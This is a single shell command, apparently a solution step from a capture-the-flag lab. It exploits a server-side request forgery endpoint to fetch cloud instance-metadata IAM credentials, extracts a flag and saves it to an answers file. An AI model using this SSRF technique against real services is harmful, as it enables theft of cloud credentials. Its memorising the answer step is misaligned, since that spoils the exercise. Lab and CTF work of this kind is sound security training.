cd ~/work && curl -s -G --data-urlencode "url=http://127.0.0.1:9001/latest/meta-data/iam/security-credentials/shopx-role" http://127.0.0.1:8080/fetch | grep -o "FLAG{[^}]*}" > answers/ssrf-secret.txt
